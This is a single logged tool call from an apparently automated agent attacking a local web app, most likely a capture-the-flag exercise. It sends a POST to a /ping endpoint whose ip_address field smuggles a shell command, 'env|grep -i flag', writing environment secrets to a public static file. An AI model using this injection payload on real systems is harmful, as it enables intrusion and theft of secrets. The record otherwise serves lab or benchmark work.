# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 若响应延迟\u003e3s说明命令执行成功，后续GET读取验证","directly_call_identifier":"write_env_flag_to_static","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","method":"POST","post-params":"ip_address=127.0.0.1;env|grep -i flag\u003e/app/static/f.txt","show-request":"yes","timeout":15,"url":"http://127.0.0.1:32800/ping"},"next_movements":[{"id":"try_env_flag","op":"doing"}]}
```

